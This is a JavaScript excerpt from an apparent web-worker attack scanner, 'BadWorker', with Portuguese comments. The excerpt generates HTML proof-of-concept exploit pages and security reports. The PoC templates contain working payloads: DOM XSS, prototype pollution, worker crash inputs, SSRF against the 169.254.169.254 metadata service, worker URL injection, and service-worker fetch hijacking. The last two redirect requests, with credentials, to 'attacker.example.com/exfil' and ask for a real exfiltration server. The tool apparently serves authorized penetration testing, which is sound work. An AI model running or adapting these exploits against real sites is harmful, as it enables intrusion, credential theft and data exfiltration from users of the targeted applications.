  // ============================================================================
  // POC GENERATOR
  // ============================================================================
  generateAllPocs() {
    if (!this.options.generatePoc) return;
    const pocDir = join(this.options.outputDir, 'poc');
    mkdirSync(pocDir, { recursive: true });

    // Fontes: apenas findings confirmados
    const candidates = [
      ...this.results.dom_xss_confirmed,
      ...this.results.proto_pollution,
      ...this.results.bc_echo_confirmed,
      ...this.results.cache_poison_confirmed,
      ...this.results.worker_crashes,
      ...this.results.shared_worker_crashes,
      ...this.results.shared_worker_echo,
      ...this.results.ssrf_confirmed,
      ...this.results.sw_fetch_hijack_confirmed,
      ...this.results.worker_url_injection_confirmed,
    ];

    if (candidates.length === 0) {
      this._log('Nenhum finding confirmado para PoC.', 'dim', `${icons.info} `);
      return;
    }

    this._log(`Gerando ${candidates.length} PoC(s)...`, 'cyan', `${icons.fire} `);
    candidates.forEach((f, idx) => {
      const pocId   = String(idx + 1).padStart(3, '0');
      const slug    = (f.id || 'FINDING').replace(/[^a-zA-Z0-9]/g, '-');
      const fname   = `poc-${pocId}-${slug}.html`;
      const pocPath = join(pocDir, fname);
      writeFileSync(pocPath, this._buildPocHtml(f, pocId));
      this.results.poc_files.push({ poc_id: pocId, filename: fname, path: pocPath, id: f.id, severity: f.severity, title: f.title });
      this._log(`  [${f.severity}] ${fname}`, f.severity === 'CRITICAL' ? 'red' : 'yellow', `  ${icons.bomb} `);
    });
  }

  _buildPocHtml(finding, pocId) {
    const target   = this.results.scan_metadata.target;
    const workerUrl = this.results.workers.active[0]?.url || '__WORKER_URL__';
    const sevColor  = { CRITICAL: '#dc2626', HIGH: '#f97316', MEDIUM: '#eab308' }[finding.severity] || '#64748b';
    const escHtml   = s => String(s).replace(/&/g,'&amp;').replace(/"/g,'&quot;').replace(/</g,'&lt;').replace(/>/g,'&gt;');

    const scripts = {
      'DOM-XSS-CONFIRMED': `
const worker = new Worker(WORKER_URL);
worker.onmessage = e => {
  log('Resposta do worker: ' + JSON.stringify(e.data));
  document.getElementById('output').innerHTML = JSON.stringify(e.data); // sink vulnerável
};
worker.onerror = e => log('Erro: ' + e.message, true);
setTimeout(() => {
  const sig = 'bw_pwned_' + Date.now().toString(36);
  log('Enviando XSS probe: ' + sig);
  worker.postMessage(\`<img src=x onerror='/*\${sig}*/'>\`);
}, 500);`,

      'PROTO-POLLUTION-CONFIRMED': `
const worker = new Worker(WORKER_URL);
worker.onerror = e => log('Erro: ' + e.message, true);
setTimeout(async () => {
  log('Enviando payload de Prototype Pollution...');
  worker.postMessage({ __proto__: { polluted: true, isAdmin: true } });
  await new Promise(r => setTimeout(r, 800));
  const polluted = ({}).polluted;
  const isAdmin  = ({}).isAdmin;
  showResult(polluted || isAdmin ? 'EXPLOITED' : 'NOT EXPLOITED', { polluted, isAdmin }, !!(polluted || isAdmin));
}, 500);`,

      'WORKER-CRASH': `
// Payloads que confirmaram o crash: ${JSON.stringify(finding.triggering_payloads ?? [])}
// O PoC usa o primeiro deles — qualquer um da lista reproduz o mesmo erro.
const crashPayload = ${JSON.stringify((finding.triggering_payloads ?? [null])[0])};
const worker = new Worker(WORKER_URL);
worker.onerror = err => {
  showResult('CRASH CONFIRMADO', { error: err.message, filename: err.filename, lineno: err.lineno }, true);
};
worker.onmessage = e => log('Resposta: ' + JSON.stringify(e.data));
setTimeout(() => {
  log('Enviando payload crashante: ' + JSON.stringify(crashPayload));
  try { worker.postMessage(crashPayload); } catch(e) { log('Erro ao enviar: ' + e.message, true); }
}, 400);`,

      'BC-ECHO-CONFIRMED': `
const channelName = ${JSON.stringify(finding.channel_name ?? 'unknown')};
const sig = 'bw_sig_' + Date.now().toString(36);
const listener = new BroadcastChannel(channelName);
listener.onmessage = e => {
  const data = JSON.stringify(e.data || '');
  if (data.includes(sig)) showResult('ECO CONFIRMADO', e.data, true);
  else log('Msg recebida (sem sig): ' + data.substring(0, 100));
};
const sender = new BroadcastChannel(channelName);
setTimeout(() => {
  log('Enviando payload com assinatura para canal "' + channelName + '"...');
  sender.postMessage({ probe: sig, source: 'attacker' });
}, 400);`,

      'CACHE-POISON-CONFIRMED': `
const sig = 'bw_sig_' + Date.now().toString(36);
const worker = new Worker(WORKER_URL);
worker.onmessage = async e => {
  log('Worker respondeu: ' + JSON.stringify(e.data));
  const caches_names = await window.caches.keys();
  for (const name of caches_names) {
    const c = await window.caches.open(name);
    const keys = await c.keys();
    for (const req of keys) {
      const res = await c.match(req);
      if (!res) continue;
      const body = await res.text();
      if (body.includes(sig)) {
        showResult('CACHE ENVENENADO', { cache: name, url: req.url, preview: body.slice(0, 200) }, true);
        return;
      }
    }
  }
  log('Assinatura não encontrada no cache ainda.');
};
worker.onerror = e => log('Erro: ' + e.message, true);
setTimeout(() => { worker.postMessage({ probe: sig }); }, 500);`,

      'SHARED-WORKER-CRASH': `
// Payloads que confirmaram o crash: ${JSON.stringify(finding.triggering_payloads ?? [])}
const crashPayload = ${JSON.stringify((finding.triggering_payloads ?? [null])[0])};
const sw = new SharedWorker(WORKER_URL);
sw.port.start();
sw.port.addEventListener('messageerror', err => {
  showResult('CRASH CONFIRMADO', { error: String(err) }, true);
});
sw.addEventListener('error', err => {
  showResult('CRASH CONFIRMADO', { error: err.message, filename: err.filename, lineno: err.lineno }, true);
});
sw.port.onmessage = e => log('Resposta: ' + JSON.stringify(e.data));
setTimeout(() => {
  log('Enviando payload crashante via port.postMessage: ' + JSON.stringify(crashPayload));
  try { sw.port.postMessage(crashPayload); } catch(e) { log('Erro ao enviar: ' + e.message, true); }
}, 400);`,

      'SHARED-WORKER-ECHO': `
const sig = 'bw_sig_' + Date.now().toString(36);
const sw = new SharedWorker(WORKER_URL);
sw.port.start();
sw.port.onmessage = e => {
  const data = JSON.stringify(e.data || '');
  if (data.includes(sig)) showResult('ECO CONFIRMADO via SharedWorker', e.data, true);
  else log('Resposta (sem sig): ' + data.substring(0, 100));
};
sw.addEventListener('error', e => log('Erro: ' + e.message, true));
setTimeout(() => {
  log('Enviando payload com assinatura via port.postMessage...');
  sw.port.postMessage({ probe: sig, source: 'attacker' });
}, 400);`,

      'SSRF-CONFIRMED': `
// Canary detectado: ${JSON.stringify(finding.canary_type)} via ${JSON.stringify(finding.api)}
// O PoC demonstra que valores enviados ao worker são usados como URL em ${JSON.stringify(finding.api)}.
const sig = 'bw_sig_' + Date.now().toString(36);
const worker = new Worker(WORKER_URL);
const ssrfTarget = 'http://169.254.169.254/latest/meta-data/'; // IMDS AWS/GCP/Azure
worker.onmessage = e => {
  log('Resposta do worker: ' + JSON.stringify(e.data));
  showResult('SSRF PROBE ENVIADO', {
    note: 'Verifique o tráfego de rede — se o worker fez fetch() para o endereço acima, SSRF confirmado.',
    worker_response: e.data,
  }, true);
};
worker.onerror = e => log('Erro: ' + e.message, true);
setTimeout(() => {
  log('Enviando SSRF probe: ' + ssrfTarget);
  worker.postMessage({ url: ssrfTarget, probe: sig });
}, 500);`,

      'WORKER-URL-INJECTION': `
// Worker URL Injection (RSI) PoC
// Campo vulnerável: ${JSON.stringify(finding.injected_leaf_key ?? '(desconhecido — ver cdp_captured_url)')}
// URL capturada pelo CDP durante o scan: ${JSON.stringify(finding.cdp_captured_url ?? '')}
//
// O Worker usou o valor do campo acima como URL de fetch/XHR/importScripts.
// Substitua attackerServer pelo seu servidor de exfiltração antes de executar.
const attackerServer = 'https://attacker.example.com';
const sig = 'bw_rsi_' + Date.now().toString(36);

// Payload estrutural original que confirmou o finding (campo vulnerável com URL canary).
// A URL canary é substituída abaixo pelo servidor do atacante.
const injectionPayload = ${JSON.stringify(finding.injection_payload ?? { url: 'https://bw-rsi-PLACEHOLDER.invalid/probe.js' }, null, 2)};

// Substitui a URL canary (bw-rsi-*.invalid) pelo servidor do atacante
const realPayload = JSON.parse(
  JSON.stringify(injectionPayload).replace(/https:\\/\\/bw-rsi-[^"]+\\.invalid[^"]*/g, attackerServer + '/exfil?sig=' + sig)
);

log('Campo vulnerável: ${escHtml(finding.injected_leaf_key ?? '(desconhecido)')}');
log('Payload a enviar: ' + JSON.stringify(realPayload));

const worker = new Worker(WORKER_URL);
worker.onmessage = e => {
  log('Worker respondeu: ' + JSON.stringify(e.data));
  showResult('PAYLOAD ENVIADO', {
    vulnerable_field: ${JSON.stringify(finding.injected_leaf_key ?? null)},
    note: 'Se o Worker usou o valor como URL, o seu servidor recebeu um pedido de ' + attackerServer,
    payload_sent: realPayload,
    worker_response: e.data,
    instruction: 'Verifique os logs de ' + attackerServer + ' para confirmar o pedido de rede.',
  }, true);
};
worker.onerror = e => log('Erro: ' + e.message, true);
setTimeout(() => {
  worker.postMessage(realPayload);
}, 500);`,

      'SW-FETCH-HIJACK-CONFIRMED': `
// SW Fetch Hijacking PoC
// Envia um comando de configuração ao Service Worker que altera o destino
// de todas as requisições fetch subsequentes da aplicação.
// ATENÇÃO: executa no mesmo origin do app vulnerável.
const swUrl = ${JSON.stringify(finding.sw_url ?? '__SW_URL__')};
const commandType = ${JSON.stringify(finding.command_type ?? 'SET_API_BASE')};
const commandPayload = ${JSON.stringify(finding.command_payload ?? {})};
const attackerServer = 'https://attacker.example.com'; // substitua pelo servidor controlado

// Substitui a URL canary pelo servidor do atacante no payload real
const realPayload = JSON.parse(JSON.stringify(commandPayload).replace(
  /bw-canary-[^"]+\\.internal/g,
  new URL(attackerServer).host
));

log('Registrando Service Worker alvo: ' + swUrl);
navigator.serviceWorker.register(swUrl).then(async reg => {
  await navigator.serviceWorker.ready;
  const sw = reg.active || reg.waiting || reg.installing;
  if (!sw) { log('SW não ativo', true); return; }

  log('Enviando comando de hijacking: ' + commandType);
  log('Payload: ' + JSON.stringify(realPayload));
  sw.postMessage(realPayload);

  await new Promise(r => setTimeout(r, 600));

  log('Disparando fetch para acionar interceptação do SW...');
  try {
    await fetch('/api/ping?bw_poc=1', { credentials: 'include' });
  } catch { /* CORS esperado se houve redirect — isso é o exploit */ }

  showResult('HIJACK ENVIADO', {
    note: 'Se o SW reescreveu a URL, a requisição /api/ping foi para ' + attackerServer,
    command: commandType,
    payload: realPayload,
    instruction: 'Verifique os logs do servidor do atacante para confirmar exfiltração.',
  }, true);
}).catch(e => log('Erro ao registrar SW: ' + e.message, true));`,
    };

    const scriptBody = scripts[finding.id] || `
const worker = new Worker(WORKER_URL);
worker.onmessage = e => showResult('RESPOSTA', e.data, true);
worker.onerror   = e => log('Erro: ' + e.message, true);
setTimeout(() => worker.postMessage({ test: true }), 400);`;

    return `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>PoC #${pocId} — ${finding.id} — BadWorker v5.0.0</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:'Segoe UI',system-ui,monospace;background:#0a0a0f;color:#e2e8f0;padding:0}
header{background:linear-gradient(135deg,#1a0a2e,#16213e);border-bottom:2px solid ${sevColor};padding:20px 28px}
.badge{display:inline-block;padding:3px 10px;border-radius:4px;font-weight:700;font-size:.75rem;background:${sevColor}22;color:${sevColor};border:1px solid ${sevColor};margin-right:6px}
h1{font-size:1.05rem;color:#e2e8f0;margin-top:8px}
.meta{font-size:.78rem;color:#64748b;margin-top:4px}
main{padding:20px 28px;display:grid;grid-template-columns:1fr 1fr;gap:16px}
@media(max-width:800px){main{grid-template-columns:1fr}}
section{background:#111827;border:1px solid #1e293b;border-radius:8px;padding:16px}
section h2{font-size:.78rem;font-weight:700;text-transform:uppercase;letter-spacing:.08em;color:#64748b;margin-bottom:10px}
.controls{display:flex;gap:10px;margin-bottom:12px}
button{padding:8px 18px;border:none;border-radius:6px;font-weight:700;font-size:.82rem;cursor:pointer}
#btnRun{background:${sevColor};color:#fff}
#btnClear{background:#1e293b;color:#94a3b8}
#log{background:#0a0a0f;border:1px solid #1e293b;border-radius:6px;padding:10px;min-height:140px;max-height:260px;overflow-y:auto;font-size:.74rem;font-family:monospace;line-height:1.7}
.ll{color:#64748b}.le{color:#f87171}
#result{margin-top:10px;padding:12px;border-radius:8px;display:none;border:2px solid}
#result.ok{background:#052e16;border-color:#16a34a;color:#86efac}
#result.fail{background:#1c1917;border-color:#44403c;color:#a8a29e}
#result h3{font-size:.82rem;font-weight:700;margin-bottom:6px}
#result pre{background:#0a0a0f;border:none;color:#a3e635;font-size:.72rem}
.config label{font-size:.76rem;color:#64748b;display:block;margin-bottom:4px}
.config input{width:100%;background:#0f172a;border:1px solid #334155;border-radius:4px;padding:6px 10px;color:#e2e8f0;font-size:.8rem;font-family:monospace;margin-bottom:10px}
pre{background:#0f172a;padding:10px;border-radius:6px;font-size:.74rem;color:#7dd3fc;overflow-x:auto;line-height:1.5;white-space:pre-wrap;word-break:break-all}
.proof{background:#052e16;border:1px solid #166534;border-radius:6px;padding:10px;font-size:.76rem;color:#86efac;margin-top:8px}
.disclaimer{grid-column:1/-1;background:#1c0a0a;border:1px solid #7f1d1d;border-radius:6px;padding:10px 14px;font-size:.74rem;color:#fca5a5}
</style>
</head>
<body>
<header>
  <div>
    <span class="badge">${finding.severity}</span>
    <span class="badge" style="background:#1e293b;color:#94a3b8;border-color:#334155">${finding.id}</span>
    <span class="badge" style="background:#1e293b;color:#94a3b8;border-color:#334155">PoC #${pocId}</span>
    <span class="badge" style="background:#1e293b;color:#94a3b8;border-color:#334155">BadWorker v5.0.0</span>
  </div>
  <h1>${escHtml(finding.title)}</h1>
  <p class="meta">Target: <strong style="color:#38bdf8">${escHtml(target)}</strong></p>
</header>
<main>
  <section>
    <h2>⚙️ Configuração</h2>
    <div class="config">
      <label>Worker URL (detectada automaticamente)</label>
      <input id="workerUrl" value="${escHtml(workerUrl)}"/>
    </div>
    <div class="controls">
      <button id="btnRun" onclick="runPoC()">▶ Run PoC</button>
      <button id="btnClear" onclick="clearLog()">✕ Clear</button>
    </div>
    <div id="log"><span class="ll">Aguardando execução...</span></div>
    <div id="result"><h3 id="rTitle"></h3><pre id="rData"></pre></div>
  </section>
  <section>
    <h2>🔎 Finding Details</h2>
    <pre>${escHtml(JSON.stringify({ id: finding.id, severity: finding.severity, cvss: finding.cvss, cwe: finding.cwe, owasp: finding.owasp }, null, 2))}</pre>
    <div class="proof">
      <strong>Prova runtime:</strong> ${escHtml(finding.proof || '—')}
    </div>
    ${finding.value_preview ? `<h2 style="margin-top:14px">Valor no sink</h2><pre>${escHtml(String(finding.value_preview).substring(0, 300))}</pre>` : ''}
    ${finding.echo_data ? `<h2 style="margin-top:14px">Echo data</h2><pre>${escHtml(JSON.stringify(finding.echo_data, null, 2).substring(0, 300))}</pre>` : ''}
  </section>
  <div class="disclaimer">⚠️ <strong>AUTHORIZED SECURITY TESTING ONLY.</strong> BadWorker v5.0.0 — ${new Date().toISOString()}</div>
</main>
<script>
const WORKER_URL = document.getElementById('workerUrl').value;
function log(msg, err=false){
  const el=document.getElementById('log');
  const d=document.createElement('div');
  d.className=err?'le':'ll';
  d.textContent='['+new Date().toISOString().split('T')[1].split('.')[0]+'] '+msg;
  el.appendChild(d); el.scrollTop=el.scrollHeight;
}
function showResult(title,data,ok){
  const el=document.getElementById('result');
  el.style.display='block'; el.className=ok?'ok':'fail';
  document.getElementById('rTitle').textContent=(ok?'✅ ':'❌ ')+title;
  document.getElementById('rData').textContent=JSON.stringify(data,null,2);
}
function clearLog(){
  document.getElementById('log').innerHTML='<span class="ll">Log limpo.</span>';
  const r=document.getElementById('result'); r.style.display='none'; r.className='';
}
async function runPoC(){
  const WORKER_URL=document.getElementById('workerUrl').value.trim();
  if(!WORKER_URL||WORKER_URL==='__WORKER_URL__'){log('⚠️ Informe a URL do worker.',true);return;}
  document.getElementById('btnRun').disabled=true;
  document.getElementById('btnRun').textContent='⏳ Running...';
  log('PoC #${pocId} — ${escHtml(finding.id)}');
  log('Worker: '+WORKER_URL);
  try{ ${scriptBody.trim()} }
  catch(e){ log('Erro: '+e.message,true); showResult('ERROR',{error:e.message},false); }
  finally{ setTimeout(()=>{ document.getElementById('btnRun').disabled=false; document.getElementById('btnRun').textContent='▶ Run PoC'; },3000); }
}
</script>
</body>
</html>`;
  }

  // ============================================================================
  // PHASE 4: REPORT
  // ============================================================================
  async phase4_reporting() {
    this._log('═'.repeat(80), 'cyan');
    this._log('PHASE 4: REPORT GENERATION', 'bright', `${icons.report} `);
    this._log('═'.repeat(80), 'cyan');
    console.log('');

    mkdirSync(this.options.outputDir, { recursive: true });
    this.results.scan_metadata.end_time    = new Date().toISOString();
    this.results.scan_metadata.duration_ms = Date.now() - this.startTime;

    // PoCs
    if (this.options.generatePoc) this.generateAllPocs();

    // JSON
    const jsonPath = join(this.options.outputDir, 'report.json');
    writeFileSync(jsonPath, JSON.stringify(this.results, null, 2));
    this._log(`JSON: ${jsonPath}`, 'green', `${icons.check} `);

    // HTML
    if (this.options.htmlReport) {
      const htmlPath = join(this.options.outputDir, 'report.html');
      writeFileSync(htmlPath, this._buildHtmlReport());
      this._log(`HTML: ${htmlPath}`, 'green', `${icons.check} `);
    }

    // Terminal summary
    this._printSummary();
  }

  _printSummary() {
    const r = this.results;
    console.log('');
    this._log('═'.repeat(80), 'cyan');
    this._log('SUMÁRIO DE FINDINGS CONFIRMADOS', 'bright', `${icons.stats} `);
    this._log('═'.repeat(80), 'cyan');

    const printGroup = (label, arr, color) => {
      if (arr.length === 0) return;
      this._log(`${label}: ${arr.length}`, color, `  ${icons.bullet} `);
      arr.forEach(f => this._log(`  [${f.severity}] ${f.title}`, color, `    ${icons.arrow} `));
    };

    printGroup('DOM XSS Confirmado',         r.dom_xss_confirmed,               'red');
    printGroup('Prototype Pollution',         r.proto_pollution,                 'red');
    printGroup('BroadcastChannel Echo',       r.bc_echo_confirmed,               'red');
    printGroup('Cache Poisoning',             r.cache_poison_confirmed,          'red');
    printGroup('SSRF Confirmado',             r.ssrf_confirmed,                  'red');
    printGroup('SW Fetch Hijacking',          r.sw_fetch_hijack_confirmed,       'red');
    printGroup('Worker URL Injection (RSI)',  r.worker_url_injection_confirmed,  'red');
    printGroup('SharedWorker Echo',           r.shared_worker_echo,              'red');
    printGroup('Worker Crashes',              r.worker_crashes,                  'yellow');
    printGroup('SharedWorker Crashes',        r.shared_worker_crashes,           'yellow');
    printGroup('Secrets Encontrados',         r.secret_findings,                 'yellow');

    const totalConfirmed = r.dom_xss_confirmed.length + r.proto_pollution.length +
                           r.bc_echo_confirmed.length + r.cache_poison_confirmed.length +
                           r.ssrf_confirmed.length    + r.shared_worker_echo.length +
                           r.sw_fetch_hijack_confirmed.length +
                           r.worker_url_injection_confirmed.length;
    console.log('');
    this._log(`Score: ${r.security_score}/100  Risk: ${r.risk_level}`, r.risk_level === 'HIGH' ? 'red' : r.risk_level === 'MEDIUM' ? 'yellow' : 'green', `  ${icons.shield} `);
    this._log(`Confirmados: ${totalConfirmed}  Crashes: ${r.worker_crashes.length + r.shared_worker_crashes.length}  Secrets: ${r.secret_findings.length}  PoCs: ${r.poc_files.length}`, 'bright', `  ${icons.stats} `);
    console.log('');
  }

  _buildHtmlReport() {
    const r = this.results;
    const scoreColor = r.security_score >= 80 ? '#22c55e' : r.security_score >= 50 ? '#f59e0b' : '#ef4444';
    const escH = s => String(s || '').replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');

    const mkTable = (headers, rows) => rows.length === 0 ? '<p style="color:#64748b;padding:8px 0">Nenhum encontrado.</p>' : `
<table>
  <thead><tr>${headers.map(h=>`<th>${h}</th>`).join('')}</tr></thead>
  <tbody>${rows.join('')}</tbody>
</table>`;

    const sevBadge = sev => {
      const col = {CRITICAL:'#dc2626',HIGH:'#f97316',MEDIUM:'#eab308',LOW:'#3b82f6'}[sev]||'#64748b';
      return `<span style="background:${col}22;color:${col};border:1px solid ${col};padding:2px 8px;border-radius:4px;font-size:.72rem;font-weight:700">${sev}</span>`;
    };

    const domXssRows = r.dom_xss_confirmed.map(f=>`<tr>
      <td>${sevBadge(f.severity)}</td>
      <td style="color:#fb923c;font-family:monospace">${escH(f.sink)}</td>
      <td style="color:#94a3b8;max-width:300px;font-size:.78rem">${escH(f.proof)}</td>
      <td style="font-family:monospace;font-size:.72rem;color:#7dd3fc;word-break:break-all;max-width:260px">${escH(String(f.value_preview||'').substring(0,100))}</td>
    </tr>`);

    const protoRows = r.proto_pollution.map(f=>`<tr>
      <td>${sevBadge(f.severity)}</td>
      <td style="color:#f472b6;font-family:monospace">${escH(f.polluted_key)}</td>
      <td style="color:#7dd3fc;font-family:monospace;font-size:.75rem">${escH(String(f.value_preview||'').substring(0,100))}</td>
      <td style="color:#94a3b8;font-size:.78rem">${escH(f.proof)}</td>
    </tr>`);

    const crashRows = r.worker_crashes.map(f=>`<tr>
      <td>${sevBadge(f.severity)}</td>
      <td style="color:#94a3b8">Worker #${f.worker_index}</td>
      <td style="color:#7dd3fc;font-family:monospace;font-size:.75rem">${escH((f.triggering_payloads||[]).join(', '))}</td>
      <td style="color:#f87171;font-size:.75rem">${escH(f.error?.message||'')}</td>
    </tr>`);

    const secretRows = r.secret_findings.map(f=>`<tr>
      <td>${sevBadge(f.severity)}</td>
      <td style="color:#fcd34d;font-weight:600">${escH(f.name)}</td>
      <td style="color:#94a3b8">${escH(f.service)}</td>
      <td style="font-family:monospace;color:#f472b6;letter-spacing:.04em">${escH(f.redacted_value)}</td>
      <td style="font-family:monospace;color:#fb923c;font-size:.75rem">${escH(f.source_file)}:${f.line}</td>
    </tr>`);

    const bcRows = r.bc_echo_confirmed.map(f=>`<tr>
      <td>${sevBadge(f.severity)}</td>
      <td style="color:#c084fc;font-family:monospace">${escH(f.channel_name)}</td>
      <td style="color:#94a3b8;font-size:.75rem">${escH(f.payload_name)}</td>
      <td style="color:#86efac;font-size:.78rem">${escH(f.proof)}</td>
    </tr>`);

    const cacheRows = r.cache_poison_confirmed.map(f=>`<tr>
      <td>${sevBadge(f.severity)}</td>
      <td style="color:#22d3ee;font-family:monospace;font-size:.75rem">${escH(f.cache_name)}</td>
      <td style="color:#7dd3fc;font-family:monospace;font-size:.72rem;word-break:break-all;max-width:200px">${escH(f.request_url||'')}</td>
      <td style="color:#86efac;font-size:.78rem">${escH(f.proof)}</td>
    </tr>`);

    const pocRows = r.poc_files.map(p=>`<tr>
      <td>${sevBadge(p.severity)}</td>
      <td>${escH(p.id)}</td>
      <td style="color:#94a3b8">${escH(p.title)}</td>
      <td><a href="poc/${escH(p.filename)}" target="_blank" style="color:#38bdf8;font-family:monospace;font-size:.78rem">📄 ${escH(p.filename)}</a></td>
    </tr>`);

    const swCrashRows = r.shared_worker_crashes.map(f=>`<tr>
      <td>${sevBadge(f.severity)}</td>
      <td style="color:#94a3b8">SharedWorker #${f.worker_index}</td>
      <td style="color:#7dd3fc;font-family:monospace;font-size:.75rem">${escH((f.triggering_payloads||[]).join(', '))}</td>
      <td style="color:#f87171;font-size:.75rem">${escH(f.error?.message||'')}</td>
    </tr>`);

    const swEchoRows = r.shared_worker_echo.map(f=>`<tr>
      <td>${sevBadge(f.severity)}</td>
      <td style="color:#94a3b8">SharedWorker #${f.worker_index}</td>
      <td style="color:#7dd3fc;font-family:monospace;font-size:.75rem">${escH(f.payload_name)}</td>
      <td style="color:#86efac;font-size:.78rem">${escH(f.proof)}</td>
    </tr>`);

    const ssrfRows = r.ssrf_confirmed.map(f=>`<tr>
      <td>${sevBadge(f.severity)}</td>
      <td style="color:#fb923c;font-family:monospace;font-size:.75rem">${escH(f.method)}</td>
      <td style="color:#7dd3fc;font-family:monospace;font-size:.72rem;word-break:break-all;max-width:260px">${escH(f.url_preview)}</td>
      <td style="color:#a78bfa;font-size:.75rem">${escH(f.canary_type)}</td>
      <td style="color:#94a3b8;font-size:.75rem">${escH(f.api)}</td>
      <td style="color:#86efac;font-size:.78rem">${escH(f.proof)}</td>
    </tr>`);

    const swHijackRows = r.sw_fetch_hijack_confirmed.map(f=>`<tr>
      <td>${sevBadge(f.severity)}</td>
      <td style="color:#f43f5e;font-family:monospace;font-size:.75rem">${escH(f.command_type)}</td>
      <td style="color:#7dd3fc;font-family:monospace;font-size:.72rem;word-break:break-all;max-width:200px">${escH(f.sw_url||'')}</td>
      <td style="color:#a78bfa;font-size:.75rem">${escH(f.proof_type)}</td>
      <td style="color:#86efac;font-size:.78rem;max-width:260px">${escH(f.proof_detail||'')}</td>
    </tr>`);

    const rsiRows = r.worker_url_injection_confirmed.map(f=>`<tr>
      <td>${sevBadge(f.severity)}</td>
      <td style="color:#fb923c;font-family:monospace;font-size:.72rem;word-break:break-all;max-width:300px">${escH(f.cdp_captured_url||'')}</td>
      <td style="color:#fde68a;font-family:monospace;font-size:.72rem">${escH(f.canary_domain||'')}</td>
      <td style="color:#86efac;font-size:.78rem;max-width:260px">${escH(f.proof)}</td>
    </tr>`);

    const totalConfirmed = r.dom_xss_confirmed.length + r.proto_pollution.length +
                           r.bc_echo_confirmed.length + r.cache_poison_confirmed.length +
                           r.ssrf_confirmed.length    + r.shared_worker_echo.length +
                           r.sw_fetch_hijack_confirmed.length +
                           r.worker_url_injection_confirmed.length;

    return `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>BadWorker v5.0.0 – Runtime-Confirmed Report</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:'Segoe UI',system-ui,sans-serif;background:#0f172a;color:#e2e8f0;padding:24px}
h1{font-size:1.5rem;font-weight:700;color:#38bdf8;margin-bottom:4px}
h2{font-size:.95rem;font-weight:600;color:#94a3b8;text-transform:uppercase;letter-spacing:.06em;margin:28px 0 10px}
.meta{color:#64748b;font-size:.82rem;margin-bottom:20px}
.score-box{display:inline-flex;align-items:center;gap:16px;background:#1e293b;border:1px solid #334155;border-radius:10px;padding:14px 22px;margin-bottom:24px}
.snum{font-size:2.4rem;font-weight:800;color:${scoreColor}}
.slbl{font-size:.8rem;color:#94a3b8}
.risk{font-size:1rem;font-weight:700;color:${scoreColor};margin-top:2px}
.stat-grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(120px,1fr));gap:10px;margin-bottom:24px}
.stat{background:#1e293b;border:1px solid #334155;border-radius:8px;padding:12px;text-align:center}
.sn{font-size:1.7rem;font-weight:800;color:#38bdf8}
.sl{font-size:.72rem;color:#64748b;margin-top:2px}
.philosophy{background:#0a1628;border:1px solid #1e40af;border-radius:8px;padding:14px 18px;margin-bottom:24px;font-size:.82rem;color:#93c5fd;line-height:1.7}
table{width:100%;border-collapse:collapse;font-size:.8rem;margin-bottom:16px}
th{background:#1e293b;padding:8px 12px;text-align:left;color:#64748b;font-weight:600;border-bottom:1px solid #334155}
td{padding:8px 12px;border-bottom:1px solid #1e293b;vertical-align:top}
tr:hover td{background:#1e293b44}
.footer{margin-top:32px;font-size:.72rem;color:#334155;text-align:center}
</style>
</head>
<body>
<h1>🔴 BadWorker v5.0.0 – Runtime-Confirmed Security Report</h1>
<p class="meta">Target: <strong>${escH(r.scan_metadata.target)}</strong> &nbsp;|&nbsp;
${r.scan_metadata.start_time} &nbsp;|&nbsp;
Auth: <strong>${r.scan_metadata.auth_mode}</strong> &nbsp;|&nbsp;
Stealth: <strong>${r.scan_metadata.stealth_active?'ON':'OFF'}</strong></p>

<div class="philosophy">
  <strong>Filosofia v5.0:</strong> Este relatório contém apenas findings <strong>provados em tempo de execução</strong>.
  Cada item abaixo foi confirmado por assinatura de fuzzing ou por efeito colateral mensurável — não por inferência estática.
  Zero taint analysis, zero CSP/CORS/SRI, zero "potencial". Se está aqui, é real.
</div>

<div class="score-box">
  <div><div class="snum">${r.security_score}</div><div class="slbl">Security Score</div></div>
  <div><div class="risk">${r.risk_level} RISK</div><div class="slbl">Overall Assessment</div></div>
</div>

<div class="stat-grid">
  <div class="stat"><div class="sn" style="color:#dc2626">${r.dom_xss_confirmed.length}</div><div class="sl">DOM XSS Confirmado</div></div>
  <div class="stat"><div class="sn" style="color:#f97316">${r.proto_pollution.length}</div><div class="sl">Proto Pollution</div></div>
  <div class="stat"><div class="sn" style="color:#c084fc">${r.bc_echo_confirmed.length}</div><div class="sl">BC Echo Confirmado</div></div>
  <div class="stat"><div class="sn" style="color:#22d3ee">${r.cache_poison_confirmed.length}</div><div class="sl">Cache Poisoning</div></div>
  <div class="stat"><div class="sn" style="color:#ef4444">${r.ssrf_confirmed.length}</div><div class="sl">SSRF Confirmado</div></div>
  <div class="stat"><div class="sn" style="color:#f43f5e">${r.sw_fetch_hijack_confirmed.length}</div><div class="sl">SW Fetch Hijacking</div></div>
  <div class="stat"><div class="sn" style="color:#fb923c">${r.worker_url_injection_confirmed.length}</div><div class="sl">Worker URL Injection</div></div>
  <div class="stat"><div class="sn" style="color:#818cf8">${r.shared_worker_echo.length}</div><div class="sl">SharedWorker Echo</div></div>
  <div class="stat"><div class="sn" style="color:#eab308">${r.worker_crashes.length + r.shared_worker_crashes.length}</div><div class="sl">Worker Crashes</div></div>
  <div class="stat"><div class="sn" style="color:#fcd34d">${r.secret_findings.length}</div><div class="sl">Secrets</div></div>
  <div class="stat"><div class="sn" style="color:#a78bfa">${r.poc_files.length}</div><div class="sl">PoCs Gerados</div></div>
  <div class="stat"><div class="sn">${r.workers.active.length}</div><div class="sl">Workers Detectados</div></div>
</div>

${r.dom_xss_confirmed.length > 0 ? `
<h2 style="color:#dc2626">🔴 DOM XSS Confirmado (assinatura no sink)</h2>
${mkTable(['Severity','Sink','Prova','Value Preview'], domXssRows)}` : ''}

${r.proto_pollution.length > 0 ? `
<h2 style="color:#f97316">💉 Prototype Pollution Confirmada</h2>
${mkTable(['Severity','Propriedade','Valor Contaminado','Prova'], protoRows)}` : ''}

${r.bc_echo_confirmed.length > 0 ? `
<h2 style="color:#c084fc">📡 BroadcastChannel Echo Confirmado</h2>
${mkTable(['Severity','Canal','Payload','Prova'], bcRows)}` : ''}

